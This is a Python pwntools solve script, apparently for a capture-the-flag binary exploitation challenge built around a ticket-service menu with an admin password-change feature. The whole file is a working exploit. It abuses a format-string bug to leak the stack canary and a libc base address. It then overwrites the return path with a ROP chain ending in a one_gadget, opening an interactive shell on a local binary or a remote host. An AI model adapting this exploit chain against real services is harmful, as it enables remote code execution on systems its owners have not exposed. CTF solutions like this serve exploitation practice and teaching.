from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chal_patched"
exe = ELF(_path)
libc = ELF("./libc.so.6", checksec=False)
_arch = 64
context.binary = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    if(_arch == 64):
        return p64(_data, endian = 'little')
    return p32(_data, endian = 'little')

def _log(_str, _data):
    print(f"{_str}: {hex(_data)}")

chall = conn()

def _op(_rgx, _data):
    chall.sendafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def _send(_data):
    _op(b'3. Service Login', b'1\n')
    _op(b'your here:', _data)

_psswd = 65793

def _fmt(payload):
    _op(b'3. Service Login', b'3\n')
    _op(b'Admin Password', str(_psswd).encode() + b'\n')
    _op(b'2. reset all Tickets', b'1\n')
    _op(b'Enter new Password', payload)

def _leak(_idx):
    payload = b'%' + str(_idx).encode() + b'$p\n'
    _fmt(payload)
    chall.recvuntil(b'Password changed to\n')
    return int(chall.recvuntil(b'=')[:-1], 16)

def main():
    payload = flat({30: b'\xaa\n'})
    _op(b'your here:', payload)
    for i in range(4):
        _send(payload)
    payload = b'a' * 4 + b'\x01\x01\x01\n'
    _send(payload)
    _canary = _leak(7)
    print(hex(_canary))
    libc.address = _leak(1) - 0x1ed723
    _log("Libc", libc.address)
    _one_gadget = libc.address + 0xe3afe
    _pop_r12_13_15 = libc.address + 0xef194
    payload = p(0x1337) + p(_canary) + p(0) + p(_pop_r12_13_15) + p(0) * 3 + p(_one_gadget) + b'\n'
    _fmt(payload)
    check()

if __name__ == "__main__":
    main()
